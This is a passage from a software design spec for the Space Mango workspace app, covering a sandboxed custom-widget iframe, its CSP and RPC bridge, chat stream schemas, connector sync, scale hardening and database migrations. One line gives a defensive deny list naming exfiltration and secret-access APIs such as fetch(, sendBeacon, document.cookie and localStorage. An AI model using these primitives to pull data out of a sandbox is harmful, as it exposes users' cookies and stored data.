    html: string; // Self-contained bundle <= 98,304 bytes validated by widget-synthesizer.js
    heightMode: 'auto' | 'fixed';
    minHeightPx?: number; // default 240
    maxHeightPx?: number; // default 960
    boundEntityIds: string[];
    capabilities: Array<'read' | 'write' | 'request_action'>;
    themeTokens?: string[];
    previewSummary?: string;
  };
}

export type AppSpecDiffOpV4 =
  | { op: 'upsert_custom_widget'; cardId: string; viewId: string; block: CustomWidgetBlockSpec }
  | { op: 'remove_block'; cardId: string; viewId: string; blockId: string }
  | { op: 'reorder_cards'; cardOrder: string[] };
```

#### D. `builder.js` V4.0 Layout Preservation Rule
- In V3.9, `normalizeSynthesizedDocument()` passed synthesized cards through a fixed `enrichEntityWorkspace()` template, discarding bespoke views/blocks chosen by the LLM.
- In V4.0, `normalizeSynthesizedDocument()` preserves **100% of valid LLM-composed multi-card and multi-view `blocks[]` layouts**, restricting itself to schema repair (missing IDs, valid icons/themes, default permissions, valid `yFieldId` checks) and stripping `seedRecords` for separate `createRecord()` persistence. `enrichEntityWorkspace()` runs **only** as a safety net when a generated card has `0` views or `0` valid blocks.

### 5.6 Tier-B Sandboxed Custom Widget Host Bridge Protocol (`window.__spaceMango` over Private `MessageChannel`) `[IMPLEMENTED]`

#### A. Hardened Sandbox Attributes & Host-Injected CSP
Every `custom-widget` renders inside `CustomWidgetFrame.tsx` as:
```html
<iframe
  sandbox="allow-scripts"
  referrerpolicy="no-referrer"
  srcdoc="...host-injected CSP + VEIL CSS + widget boot shim + validated widget HTML..."
></iframe>
```
- Explicitly **omits** `allow-same-origin`, `allow-forms`, `allow-top-navigation`, and `allow-popups`.
- Host prepends this non-overridable CSP `<meta>` tag:
```html
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: https:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'">
```
- **Static Security Validator (`modules/v3/widget-synthesizer.js`)**: Before persisting or mounting any widget, the validator enforces UTF-8 byte length `<= 98,304` (`96 KiB`) and rejects AST/regex patterns containing `fetch(`, `XMLHttpRequest`, `WebSocket`, `EventSource`, `navigator.sendBeacon`, `window.open`, `document.cookie`, `localStorage`, `sessionStorage`, `indexedDB`, `eval(`, `new Function`, `<script src=`, `<link rel=`, `<iframe`, `<object`, `<embed`, or `javascript:` URIs.

#### B. Zero-Flash Reveal Lifecycle & Private `MessageChannel` RPC
1. **Zero-Flash Handshake**: Host prepends opaque `VEIL_CSS` (`html, body { opacity: 0 }` over Space Mango skeleton card) and injects the `window.__spaceMango` boot shim. Upon load, iframe posts `{ type: 'sm-widget-ready' }` to `window.parent`. Host creates a fresh `MessageChannel()`, transfers `port2` via `iframe.contentWindow.postMessage({ type: 'sm-widget-connect', themeTokens }, '*', [port2])`, and applies live Space Mango CSS custom properties. Once the widget finishes initial paint and invokes `window.__spaceMango.ready()`, the host removes `VEIL_CSS`.
2. **Dynamic Sizing**: A `ResizeObserver` inside the boot shim emits `{ kind: 'height', value }` over the private port whenever document height changes; `CustomWidgetFrame.tsx` clamps container height smoothly between `minHeightPx` (`120px` floor) and `maxHeightPx` (`960px` ceiling).
3. **Typed RPC Methods on `window.__spaceMango`**:
   - `ready(): void`
   - `listRecords({ entityId, filter?, limit? }): Promise<SpaceRecord[]>`
   - `createRecord({ entityId, values }): Promise<{ status, record?, task? }>`
   - `updateRecord({ entityId, recordId, values, expectedVersion? }): Promise<{ status, record?, task? }>`
   - `deleteRecord({ entityId, recordId }): Promise<{ status }>`
   - `runQuery({ queryId }): Promise<QueryResult>`
   - `requestAction({ requestId, title, summary, actionKind, payload }): Promise<{ status: 'approved' | 'cancelled' | 'awaiting_approval', result? }>`
   - `onRecordsUpdated(cb: (payload: { entityId: string }) => void): () => void`
   - `onThemeChanged(cb: (tokens: Record<string, string>) => void): () => void`
4. **Host-Side Security & Role Ceiling**:
   - Host rejects any RPC targeting an `entityId` not declared in `block.props.boundEntityIds` or a capability not in `block.props.capabilities`.
   - Viewers (`role === 'viewer'`, `CardAccess === 'view'`) and public `/s/:token` routes force effective `capabilities = ['read']`.
   - All writes route through `POST/PATCH/DELETE /api/v3/spaces/:spaceId/entities/:entityId/records` (preserving Supabase RLS, optimistic locking, and `<1ms` Approval AST).
   - Every `requestAction(...)` call opens a native host confirmation modal (`RequestActionModal`) with plain-English review details before calling `POST /api/v3/spaces/:spaceId/cards/:cardId/widget-action` (inspired directly by Wabi's `email.write.review` safeguard).

### 5.7 Typed Chat Message Block Schema & V4.0 Additive `/api/v3/*` Endpoints `[IMPLEMENTED]`

#### A. Discriminated `NebulaMessageBlock` Union & SSE Frame Schema
```ts
export type NebulaMessageBlock =
  | { id: string; type: 'text'; text: string }
  | { id: string; type: 'tool_use'; toolUseId: string; name: string; label: string; loadingLabel?: string }
  | { id: string; type: 'tool_result'; toolUseId: string; phase: 'scheduled' | 'running' | 'succeeded' | 'failed' | 'cancelled'; summary?: string }
  | {
      id: string;
      type: 'action_card';
      toolUseId: string;
      confirmationToken: string;
      title: string;
      description: string;
      confirmLabel: string;
      cancelLabel?: string;
      actionKind: string;
      actionPayload: Record<string, unknown>;
      decision?: { outcome: 'confirmed' | 'cancelled'; userId: string; at: string };
    }
  | {
      id: string;
      type: 'question_card';
      toolUseId: string;
      question: string;
      choices: Array<{ id: string; label: string; description?: string }>;
      selectedChoiceId?: string;
    }
  | {
      id: string;
      type: 'build_card';
      taskId: string;
      title: string;
      spaceId?: string | null;
      cardId?: string | null;
      status: 'draft' | 'building' | 'ready' | 'failed' | 'cancelled';
      errorMessage?: string;
    }
  | { id: string; type: 'poll_card'; pollId: string; spaceId: string }
  | { id: string; type: 'unknown'; wireType: string };

export type NebulaStreamFrameV4 =
  | { type: 'turn_state'; turnId: string; threadId: string; status: 'in_progress' | 'completed' | 'cancelled' | 'failed'; streamGeneration: number; seq: number }
  | { type: 'message_started'; messageId: string; turnId: string; seq: number }
  | { type: 'message_delta'; messageId: string; blockId: string; textDelta: string; seq: number }
  | { type: 'message_block'; messageId: string; block: NebulaMessageBlock; seq: number }
  | { type: 'message_finished'; messageId: string; status: 'completed' | 'cancelled' | 'failed'; blocks: NebulaMessageBlock[]; seq: number }
  | { type: 'resync_required'; threadId: string; reason: string };
```

#### B. V4.0 Additive `/api/v3/*` HTTP Contract *(Strictly Additive over Section 5.4)*
| Endpoint | Request | Exact Response |
|---|---|---|
| `POST /api/v3/nebula/decisions` | `{ threadId, messageId, toolUseId, confirmationToken?, outcome: "confirmed" \| "cancelled", choiceId? }` | `{ ok: true, message, executedResult?, dispatchedJobs? }` (1-time atomic execution) |
| `POST /api/v3/nebula/turns/:turnId/stop` | `{ threadId }` | `{ turnId, status: "cancelled" }` |
| `POST /api/v3/spaces/:spaceId/cards/:cardId/move` | `{ targetSpaceId, targetIndex? }` | `{ movedCardId, sourceSpace, targetSpace }` (`owner`/`editor` on both Spaces) |
| `POST /api/v3/spaces/:spaceId/cards/:cardId/copy` | `{ targetSpaceId, includeData?: boolean }` | `{ copiedCard, targetSpace }` (`includeData` clones remapped entity records) |
| `GET /api/v3/home/pins` & `POST /api/v3/home/pins` | — / `{ spaceId, cardId }` | `{ pins: HomePinInfo[] }` / `{ pin, pins }` (`201`) |
| `DELETE /api/v3/home/pins/:pinId` & `PATCH /api/v3/home/pins/order` | — / `{ orderedPinIds: string[] }` | `{ deletedId }` / `{ pins }` |
| `POST /api/v3/spaces/:spaceId/polls` | `{ cardId?, threadId?, question, options: string[], allowMultiple?, anonymous? }` | `{ poll }` (`201`) |
| `POST /api/v3/spaces/:spaceId/polls/:pollId/vote` & `/close` | `{ optionIds: string[] }` / `{}` | `{ poll }` (with aggregated counts; strips voter identity if `anonymous`) |
| `POST /api/v3/spaces/:spaceId/cards/:cardId/widget-action` | `{ requestId, actionKind, title, payload }` | `{ status: "executed" \| "awaiting_approval", result?, task? }` |

### 5.8 Petri Runtime AG-UI SSE Stream, Space Command & Future-Tier Seams Contract (`PK-01`–`PK-03`) `[IMPLEMENTED]`

Mounted by `apps/fluid-workspace/modules/petri-runtime/router-petri.js` whenever `PETRI_KERNEL_V1_ENABLED !== '0'` (also aliased at `/spaces/:spaceId/stream` and `/spaces/:spaceId/command` via `matchPetriPath`):

#### A. `GET /api/v3/spaces/:spaceId/stream` (AG-UI Resumable SSE)
- **Auth & Initial Snapshot vs. Cursor Replay**:
  - Calls `AuthzProvider.authorizeSpaceRead(actorId, tenantId, spaceId)`; returns `403 { error: { code: 'FORBIDDEN', message } }` if unauthorized.
  - **Initial Connect (no `after_seq` query param and no `Last-Event-ID` header):** Emits `event: STATE_SNAPSHOT`, `id: <latestSeq>`, `data: { spaceId, latestSeq, blocks }` with `blocks` filtered through `filterBlocksForRecipient`.
  - **Reconnect / Replay (`?after_seq=<n>` or `Last-Event-ID` header):** Replays `space_event_log` rows after `cursorSeq` in batches of `200`, filtering each event through `filterEventForRecipient`.
- **Single-Connection Wakeup, Heartbeat & Mid-Stream Revocation**:
  - Subscribes to `PgNotifyFanout.subscribe(spaceId, ...)` (1 dedicated `LISTEN space_events` DB connection per Cloud Run instance) and emits `: heartbeat\n\n` every `20_000ms` with `X-Accel-Buffering: no`.
  - Re-validates `authorizeSpaceRead` on every drain pass and every replayed/new event; if membership or grant is revoked mid-stream, immediately emits `event: ACCESS_REVOKED` (`{ spaceId, message }`) and closes the SSE response.
- **SSE Event Types**: `STATE_SNAPSHOT`, `STATE_DELTA` (`block_patch` / `block_delete` / `layout_init` / `block_error`), `INTERRUPT`, `UPGRADE_REQUIRED`, `SPACE_QUERY_RESULT`, `HIGHLIGHT`, `SOURCE_PREVIEW_BLOCK`, `PERMISSION_UPDATED`, `AG_UI_TOAST`, `stale_patch_discarded`, `ACCESS_REVOKED`.

#### B. `POST /api/v3/spaces/:spaceId/command` (Discriminated `SpaceCommandPayloadSchema`)
Validated by Zod `SpaceCommandPayloadSchema` (`400 INVALID_COMMAND` on schema failure); supports header `x-petri-drain-mode: sync | manual` (defaults to background `setImmediate` drain):

| `commandType` | Request Payload | Behavior & Exact HTTP Responses |
|---|---|---|
| **`ui_mutation`** | `{ commandType: 'ui_mutation', blockId, cardId?, blockType?, expectedVersion, operation: 'upsert_props' \| 'filter' \| 'move' \| 'delete', propsPatch? }` | Checks write role (`owner` / `editor` / `member` + Card `use`/`shape` access → `403 FORBIDDEN`). Executes atomic `mutateBlockCas` against `space_blocks`; returns `409 VERSION_CONFLICT` on stale `expectedVersion`, or emits `STATE_DELTA` + returns `200 { ok: true, block, eventSeq }`. |
| **`confirm_operation`** | `{ commandType: 'confirm_operation', operationId, selectedOptionId? }` | Commits or cancels a bound `PERMISSION_ADMIN` confirmation (`nebula_confirmations` → `403 FORBIDDEN` if non-owner, `409 CONFIRMATION_INVALID` if missing/expired/consumed) OR resumes an `awaiting_confirmation` `SPACE_BUILD` run (resolving competing ontology options and fanning out `SPACE_BUILD`); returns `200 { ok: true, applied, status, ... }`. |
| **`dispatch_utterance`** | `{ commandType: 'dispatch_utterance', clientRequestKey, utterance, activeEntityIds?: string[], requestedPaidFeature?: 'serverless_notebooks' \| 'nvidia_auto_ontology' }` | Verifies `authorizeSpaceRead` (`403 FORBIDDEN`), invokes `dispatchUtterance`, handles `blockedByEntitlement` (`UPGRADE_REQUIRED`) or `interrupted` (`INTERRUPT`), and returns `200` (when `x-petri-drain-mode: sync`) or `202` (`manual`/async) `{ ok: true, runId, dispatched }`. |

#### C. 4 Future-Tier Seams (`packages/petri-kernel/src/interfaces.ts`)
- **`OntologyProvider.resolveContext(input)`**: Stage 1 `CatalogOntologyProvider` → Stage 3 Paid **NVIDIA Auto Ontology** (`nvidia_auto_ontology` feature / `ontology_paid` lane).
- **`ComputeRunner.hydrateBlock(input)`**: Stage 1 `ReadOnlyConnectorRunner` (`3s` SLA) → Stage 2 Paid **Serverless Agent Notebooks** via **gVisor + DuckDB/Polars** (`serverless_notebooks` feature / `compute_paid` lane).
- **`AuthzProvider` (`authorizeSpaceRead`, `filterBlocksForRecipient`, `filterEventForRecipient`, `authorizeAdminAction`)**: Stage 1 `PostgresRebacAuthzProvider` → **OpenFGA** external ReBAC.
- **`EntitlementGate.checkFeature(tenantId, actorId, feature)`**: Stage 1 `DefaultEntitlementGate` (`tenant_entitlements` table: `free` | `pro` | `enterprise` + `features_json` + `monthly_compute_budget_microcents`).

### 5.9 Space Mango V5.2 Safe Formulas, Deterministic Actions, Actionable Blocks, Unified Connectors & Full `v4.0` Remix (`FB-01`, `FB-03`, `FB-04`) `[IMPLEMENTED]`

#### A. Zero-Eval Formula Engine (`packages/space-spec/src/formula.ts` & `SpaceFieldDefinition.formula`)
- **Schema (`packages/space-spec/src/space-document.ts`)**: `SpaceFieldDefinition` adds optional `formula?: string` and `precision?: number` (`0..10`), validated at schema time and on `update_field_meta` diffs by `validateFormulaSyntax()`. Computed formula fields are automatically excluded from generated input forms (`getEntityFormFieldIds` in `compact-blueprint.ts`).
- **Safe Recursive-Descent Evaluator (`formula.ts`)**: Tokenizes, parses (`MAX_EXPRESSION_LENGTH = 2000`, `MAX_AST_DEPTH = 64`), and evaluates expressions (`evaluateFormula(expression, rowValues, helpers)`) with **zero `eval()` / `new Function()`**, safe division-by-zero (`0`), non-`NaN`/finite normalization (`normalizeResult`), arithmetic/comparison/logical operators (`+`, `-`, `*`, `/`, `%`, `==`, `!=`, `<`, `<=`, `>`, `>=`, `&&`, `||`, `!`), and 7 pure built-ins: `round(x, decimals?)`, `min(...)`, `max(...)`, `abs(x)`, `coalesce(...)`, `if(cond, thenVal, elseVal?)`, and `days_until(dateStr)`.

#### B. `$0`-Token Deterministic Action Runner (`SpaceActionStep` & `actionRunner.ts`)
`SpaceActionDefinition.steps?: SpaceActionStep[]` validates a 5-variant discriminated union (`SpaceActionStepSchema` in `space-document.ts`), executed sequentially at **`$0` LLM cost** by `executeDeterministicAction()` (`apps/space-mango-web/src/features/v3-desk/desk/actionRunner.ts`) with in-flight record version tracking across chained steps:

```ts
export type SpaceActionStep =
  | { kind: 'set_fields'; entityId?: string; values: Record<string, unknown> }
  | { kind: 'increment_field'; entityId?: string; fieldId: string; delta?: number }
  | { kind: 'create_record'; entityId: string; values: Record<string, unknown> }
  | { kind: 'navigate_card'; targetCardId: string; targetViewId?: string }
  | { kind: 'sync_connector'; queryId: string };
```

#### C. Actionable Tier-A Blocks (`apps/space-mango-web/src/features/v3-desk/blocks/`)
| Block | File | Capabilities (`$0` LLM Runtime) |
|---|---|---|
| **`ChecklistBlock`** | `blocks/checklist/index.tsx` | **DB-persistent**: binds to boolean or status-option fields (`resolveStatusDoneOptions`), toggles via `onUpdateRecord` with optimistic state + rollback + `recordVersion` CAS, and provides an inline `"Add item"` form calling `onCreateRecord` (preserving static `items[]` fallback when unbound). |
| **`QuickLogBlock`** | `blocks/quick-log/index.tsx` | **1-tap presets**: `normalizeQuickLogPresets` normalizes numeric, string, and `{ label, values }` presets into 44px touch-target pills alongside the primary quick-log CTA, firing immediate `onCreateRecord` writes with visual check confirmation. |
| **`ChartBlock`** | `blocks/chart/index.tsx` | **Declarative `aggregate` + `dateBucket`**: computes `sum`, `count`, `avg`, `min`, or `max` (`finalizeAggregation`) with `none` \| `day` \| `week` \| `month` date bucketing (`resolveChartBucket`) sorted chronologically across Recharts `bar`, `line`, `area`, and `donut` charts. |
| **`KanbanBoardBlock`** | `blocks/kanban/index.tsx` | **Drag-and-drop + inline `+ Add`**: HTML5 drag-and-drop across status columns (`onDragStart`/`onDragOver`/`onDrop` with optimistic column moves and accessible `Move →` fallback) plus per-column inline `+ Add` creation form (`handleColumnAdd`). |

#### D. Unified 13 OAuth Connector Dispatch & `$0`-Token Sync (`query-connector.js`, `router.js`, `router-petri.js`)
1. **`SpaceQueryDefinition.connectorSource`**: `SpaceQueryConnectorSourceSchema` adds `{ connectorId, operation, params?, fieldMap?, ttlSec? }` to declarative Space queries.
2. **Unified 13-Adapter Dispatch (`apps/fluid-workspace/modules/v3/tools/query-connector.js`)**: `execQueryConnector` routes across all **13 catalog adapters** (`google`, `slack`, `notion`, `linear`, `github`, `dropbox`, `trello`, `google-drive`, `microsoft-365`, `airtable`, `hubspot`, `zoom`, `jira` via `DEFAULT_CONNECTOR_OPERATIONS`), enforces read-only boundaries (`WRITE_INTENT_PATTERN` → `WRITE_REQUIRES_PROPOSE_ACTION`), applies `applyFieldMap(items, fieldMap)` (`sourceKey -> targetFieldId`, supporting dot-paths), normalizes heterogeneous adapter responses (`normalizeConnectorItems`), and enforces `capOutputTo4KiB` for LLM tool calls.
3. **`POST /api/v3/spaces/:spaceId/queries/:queryId/sync` (`router.js`)**: Executes deterministic **`$0`-LLM (`llmTokens: 0`)** connector sync for `owner`/`editor`/`member` callers (`viewer` → `403 FORBIDDEN`) under a **3s SLA `AbortController`** (`504 TRANSITION_TIMEOUT`, `403 CONNECTOR_FORBIDDEN`), optionally upserts synced rows into `targetEntityId` (deduping on `fld_external_id`/`external_id`), and publishes `STATE_DELTA` (`deltaType: 'query_sync'`) via `PgNotifyFanout`.
4. **Petri 3s SLA Wiring (`createConnectorPoolComputeRunner` in `router-petri.js`)**: Wires `ReadOnlyConnectorRunner` (`slaMs = 3000`) directly to `execQueryConnector` + per-actor `connectorPool` principal resolution so `SPACE_BUILD` `data_hydrate` transitions hydrate live connector blocks within the 3s SLA.

#### E. Full `v4.0` Viral Remix, Populated `/s/:token` Previews & Card ACLs (`space-sharing.js`, `ShareSheet.tsx`)
1. **Full `v4.0` Blueprint Preservation & Optional Starter Rows (`remixFromShareToken` in `space-sharing.js`)**: Uses `sanitizeDocumentForRemix(sourceDoc, { preserveDocs: true })` and `pruneRemixedDocument` to preserve `docs` (cloning `space_docs` with `redactRestrictedDocEmbeds`), `actions`, `aiTasks`, `companion`, and `version: '4.0'` while stripping owner-private Cards/entities/actions. When `includeStarterRecords: true` (or the link's `includeSampleData` flag is enabled), copies up to 25 starter rows per exposed entity into the remixed Space.
2. **Populated `/s/:token` Previews (`resolveShareToken`)**: Hydrates `recordsByEntity` (up to 50 sanitized preview records per exposed entity), embed-redacted `docsById`, computed `queries`, and `reactionsByCard` so `/s/:token` renders live populated Cards instead of empty shells.
3. **Non-Revoking Share Links & Card ACLs (`createShareLink` & `ShareSheet.tsx`)**: `createShareLink` defaults `revokeExisting = false` so creating a new share link does not silently invalidate prior active links (explicit revocation uses `revokeShareLink`). `ShareSheet.tsx` exposes per-Card access selectors for all 3 collaborator roles (`editor`, `member`, `viewer` across `none` | `view` | `use` | `shape`) plus the `"Include starter rows when copied"` (`includeSampleData`) toggle.

### 5.10 Space Mango V5.3 Semantic Endpoints & `100` → `100,000+` Concurrent User Scale Hardening (`ONT-02`, `SC-01`, `SC-02`) `[IMPLEMENTED]`

#### A. Semantic Auto-Ontology HTTP Endpoints (`apps/fluid-workspace/modules/v3/router.js`)
| Endpoint | Auth & Entitlement | Contract & Behavior |
|---|---|---|
| **`POST /api/v3/spaces/:spaceId/semantic/check-answerable`** | Space member (`store.getSpace`) | Runs `autoOntology.discoverTurnContext({ tenantId, actorId, question })` across caller-authorized Spaces and returns `{ answerability, compactSubgraphPrompt, canonicalBuilderHint }` (`verdict: 'answerable' \| 'ambiguous_metric' \| 'missing_data'`). |
| **`POST /api/v3/semantic/import-osi`** | `tenant_entitlements.plan_tier === 'enterprise'` (`403 FORBIDDEN` otherwise) | Invokes `autoOntology.importNvidiaAutoOntologyBatch`, parses OSI YAML (`apiVersion: 'osi.space-mango/v1'`) or JSON via `importPortableOntologyYaml`, rejects any reference to a `spaceId` outside caller's `allowedSpaces` (`403`), stamps `providerSource: 'nvidia_auto_ontology'`, and returns `{ imported: { concepts, joinPaths, metrics, actions } }`. |

#### B. `100` → `100,000+` Concurrent User Scale Hardening (`SC-01` & `SC-02`)
| Bottleneck Eliminated | Solution Implemented | Exact Files |
|---|---|---|
| **`6× getSpaceDetail()` SSE Amplification** | Replaced full-Space detail reads on every SSE auth/drain pass with 1-row ACL SQL (`COALESCE(m.role, CASE WHEN s.owner_user_id = $2 THEN 'owner' END)`), pre-resolved per-subscriber auth scopes, and generation-fenced LRU `aclCache` (`aclGenerations`, `ACL_TTL_MS = 2000`, `invalidateAcl(spaceId)`). | `apps/fluid-workspace/modules/petri-runtime/router-petri.js` |
| **Unbounded Slow-Consumer SSE Buffering** | `writeSseFrame` checks `res.write(frame)` return value and awaits `'drain'` (with `10_000ms` slow-consumer timeout + listener cleanup) before writing subsequent frames. | `apps/fluid-workspace/modules/petri-runtime/router-petri.js` |
| **DB Pool Exhaustion & Rate-Limit Round-Trips** | Reuses singleton Cloud SQL `pg.Pool` (or 5-connection URL-cached `resolveSharedPool`), uses dedicated standalone `LISTEN` client (`createCloudSqlDedicatedClient` / `dedicatedClientFactory`), and executes rate-limit + daily spend metering in 1 RPC (`public.consume_rate_limit_token`). | `apps/fluid-workspace/modules/v3/{ephemeral-store.js,subagent-runtime.js}`, `apps/fluid-workspace/modules/petri-runtime/pg-fanout.js`, `src/db/index.ts` |
| **Local-Only Turn Cancellation** | `stopNebulaTurn` writes `setTurnCancelFlag({ turnId, ttlSeconds: 300 })` to shared Postgres ephemeral store while `runNebulaTurn` polls `isTurnCancelled` across Cloud Run instances mid-stream. | `apps/fluid-workspace/modules/v3/{nebula-orchestrator.js,ephemeral-store.js}` |
| **Uncached Static Frontend Bundles** | `isImmutableViteAsset(pathname)` sets `Cache-Control: public, max-age=31536000, immutable` strictly on hashed `/assets/*` JS/CSS/media bundles while keeping HTML/API `no-store`. | `apps/fluid-workspace/server.js` |
| **Full-Table Record Scans & Unbounded Writes** | `createRecord` / `updateRecord` use `O(1)` writes with `loadDependencyRecords` capped at `2001` rows (`409 DEPENDENCY_GRAPH_TOO_LARGE`); `listRecords` supports keyset cursor pagination `(updated_at, id) < ($3::timestamptz, $4)` (cap `5000`); `getSpaceDetail` bounds `maxRecords` (`1000` default, `5000` max). | `apps/fluid-workspace/modules/v3/store/{records.js,spaces-pg.js}` |
| **Unbounded `space_event_log` Growth** | `pruneOldSpaceEvents({ maxAgeMs, batchLimit })` (`7`-day default via `PETRI_EVENT_RETENTION_MS`) sweeps aged events every `60_000ms` in `startPetriWorkerLoop`. | `apps/fluid-workspace/modules/petri-runtime/store-adapter.js`, `apps/fluid-workspace/worker.js` |
| **Single-Broker Fanout Lock-In** | `createEventFanout({ mode, externalAdapter })` (`PETRI_FANOUT_PROVIDER`, default `'pg_notify'`) exposes a sharded `EventFanoutProvider` seam (`subscribe`, `publishLocal`, `getStats`, `close`) for Redis/NATS external adapters when scaling beyond single-DB `LISTEN/NOTIFY`. | `apps/fluid-workspace/modules/petri-runtime/pg-fanout.js` |

---

## 6. Data Ownership, Security & Pragmatic Scalable Database Architecture

### 6.1 Pragmatic Startup-to-Scale Postgres Architecture (Lean Today, Clean Scale Triggers Tomorrow)

| Principle | Implemented Now (Day 1 — Lean & Fast) | Triggered Scale Upgrade (Only When Needed) |
|---|---|---|
| **Serverless Connections** | Connect Vercel Functions exclusively via **Supavisor Transaction Pooler (`:6543`, `prepare: false`)** — never direct `:5432`. | Read replicas for analytics queries when >50% primary CPU. |
| **JSONB Operational Records (`space_records`)** | Canonical `values_json (jsonb)` keyed by immutable `fieldId` + **`GIN (values_json jsonb_path_ops)`** (~60% smaller than default GIN) + **`FILLFACTOR = 80`** (HOT updates) + `tenant_id` denormalized with composite partial index `(tenant_id, space_id, entity_id) WHERE NOT archived`. | **At >5M–10M rows**: Add indexed typed hot-slots (`slot_num_1`, `slot_date_1`) for range/sort queries and **`HASH (tenant_id)`** partitioning (or enterprise cell isolation by `tenant_id`). |
| **Living Docs (`space_docs`)** | Dedicated `space_docs` table (`id`, `tenant_id`, `space_id`, `card_id`, `title`, `doc_json jsonb` Tiptap AST, `markdown_cache text`, `search_tsv tsvector`, `record_version int`, `updated_by`, `updated_at`) with optimistic locking & Card ACL RLS. | Optional Yjs CRDT state column (`yjs_state bytea`) over Supabase Realtime Broadcast when multi-cursor simultaneous typing is prioritized. |
| **Temporal Hybrid Memory (`memory_episodes` + `memory_edges`)** | **Single real memory store in Postgres 17**: (1) **Indexed Text & Graph Search** combining Postgres `tsvector`/trigram FTS + `memory_edges` (`<15ms`, catches exact names/SKUs; `pgvector` HNSW `[DEFERRED per OD-4 / V41-09]`); (2) **Bi-Temporal Supersession** (`valid_from`, `valid_to`, `superseded_by_id`) so corrections close old rows (`WHERE valid_to IS NULL` never serves stale contradictions) and `forget` hard-deletes episodes + linked edges; (3) Lightweight **`memory_edges`** (`tenant_id, subject, relation, object, episode_id, valid_to`) for `<5ms` 1–2 hop recursive CTE traversal with native RLS. | **Only for enterprise 3+ hop deep-corpus graph tiers (with frontier extraction models)**: Flip `ENABLE_ASYNC_GRAPHITI=true` to drain `memory_episodes.graphiti_status` outbox to `context-gateway.js` with zero data migration. |
| **Telemetry & Audit Growth** | Indexed by `(tenant_id, created_at DESC)` in `audit_logs` & `ai_usage_ledger`. | **At >10M log rows**: Convert to monthly **`RANGE (created_at)`** partitions for O(1) retention drops. |
| **Additive-Only `fieldId` Safety** | Label/option/min/max edits mutate metadata on the same `fieldId` (`$0` migration). Type changes mint a new immutable `fieldId` and keep prior data safely in `retained_values (jsonb)`. | — |

### 6.2 Canonical Multi-Tenant Schema (`[IMPLEMENTED IN SUPABASE]` — Project `hnhjvqawapvethogmndl`, **26 Live Tables**)
Base 17 tables (`202611250001_v3_spaces_schema.sql`) → 19 tables (`202611250002_v3_lean_clean_build.sql`) → 20 tables (`202611250003_v3_subagent_jobs.sql`, adding `v3_subagent_jobs`) → 23 tables (`202611250004_v4_hybrid_widgets_and_chat_blocks.sql`, adding `home_pins`, `space_polls`, `space_poll_votes`) → **26 live tables** (`202612010001_v41_rate_limits.sql` + `202612010003_v41_product_events.sql`, adding `rate_limits`, `user_daily_ai_spend`, `product_events`):

- **Identity & Governance (7)**: `tenants`, `spaces`, `space_revisions`, `space_members`, `card_permissions`, `share_links` (SHA-256 `token_hash` only), `user_desk_state`.
- **Operational Data, Living Docs, Portability & Social (7)**: `space_entities`, `space_records`, `space_docs`, `card_reactions`, `home_pins`, `space_polls`, `space_poll_votes`.
- **Orchestrator, Async Sub-Agents, Approvals, Temporal Memory & Connectors (9)**: `nebula_threads`, `nebula_messages`, `v3_subagent_jobs` (async build/widget/analyst jobs), `tasks` (Approval AST waits & bounded `aiTasks`), `connector_credentials` (AES-256-GCM), `memory_episodes`, `memory_edges`, `ai_usage_ledger`, `audit_logs`.

### 6.3 Security & Realtime Contracts
1. **Server-Side + RLS Enforcement**: Every CRUD, Living Doc edit, query, CSV export, Nebula turn, Sub-Agent job, and Code Mode RPC enforces membership + `card_permissions` via `(select auth.uid())` RLS.
2. **Code Mode Sandbox Isolation (`@ai-sdk/code-mode`)**: Untrusted LLM plans run inside Node 22+ QuickJS with zero raw network/FS/env secrets; all tools are host-provided caller-scoped connectors. Proposed writes create `awaiting_approval` tasks in Space Mango's Cross-Space Inbox.
3. **Share-Link Hygiene (`/s/:token`)**: SHA-256 hash stored only; `resolve` strips owner-private Cards/Docs/rows; `remix` clones `AppSpec` schema & starter doc templates only (`0` private records).
4. **Supabase Realtime Private Channels**: `user:{userId}:jobs` (async Sub-Agent progress & ready tiles), `space:{id}:data:{cardId}`, `space:{id}:presence`, `space:{id}:session:{sessionId}` guarded by `realtime.messages` RLS; `personal` Nebula threads are never broadcast.

### 6.4 Space Mango V4.0 Database Migration (`202611250004_v4_hybrid_widgets_and_chat_blocks.sql`) & Tier-B Security Controls `[IMPLEMENTED]`

V4.0 extends Supabase Postgres 17 non-destructively from **20 → 23 tables** (ZERO `DROP TABLE`, ZERO `DROP POLICY`) via `supabase/migrations/202611250004_v4_hybrid_widgets_and_chat_blocks.sql`:

1. **`ALTER TABLE public.nebula_messages`**:
   - Adds `blocks_json jsonb NOT NULL DEFAULT '[]'::jsonb`, `turn_id text`, `status text NOT NULL DEFAULT 'completed' CHECK (status IN ('in_progress', 'completed', 'cancelled', 'failed'))`, `revision integer NOT NULL DEFAULT 1`, and `client_id text`.
   - Adds unique partial idempotency index `ON public.nebula_messages (thread_id, client_id) WHERE client_id IS NOT NULL`.
2. **`ALTER TABLE public.v3_subagent_jobs`**:
   - Adds `thread_id text` and `message_id text` so live chat `build_card` pills bind directly to background job progress and `AbortSignal` cancellation.
3. **`CREATE TABLE IF NOT EXISTS public.home_pins`**:
   - Columns: `(id text PRIMARY KEY, tenant_id text NOT NULL REFERENCES public.tenants(id) ON DELETE CASCADE, user_id uuid NOT NULL, space_id text NOT NULL REFERENCES public.spaces(id) ON DELETE CASCADE, card_id text NOT NULL, position integer NOT NULL DEFAULT 0, created_at timestamptz NOT NULL DEFAULT now(), UNIQUE (user_id, space_id, card_id))`.
   - Strict owner-only RLS policies (`user_id = (SELECT auth.uid())`).
4. **`CREATE TABLE IF NOT EXISTS public.space_polls`**:
   - Columns: `(id text PRIMARY KEY, tenant_id text NOT NULL REFERENCES public.tenants(id) ON DELETE CASCADE, space_id text NOT NULL REFERENCES public.spaces(id) ON DELETE CASCADE, card_id text, thread_id text, question text NOT NULL, options_json jsonb NOT NULL DEFAULT '[]'::jsonb, allow_multiple boolean NOT NULL DEFAULT false, anonymous boolean NOT NULL DEFAULT false, status text NOT NULL DEFAULT 'open' CHECK (status IN ('open', 'closed')), created_by uuid NOT NULL, created_at timestamptz NOT NULL DEFAULT now(), closed_at timestamptz)`.
   - RLS: Space members read (`is_space_member(space_id)`); creators and `owner`/`editor` create/close.
5. **`CREATE TABLE IF NOT EXISTS public.space_poll_votes`**:
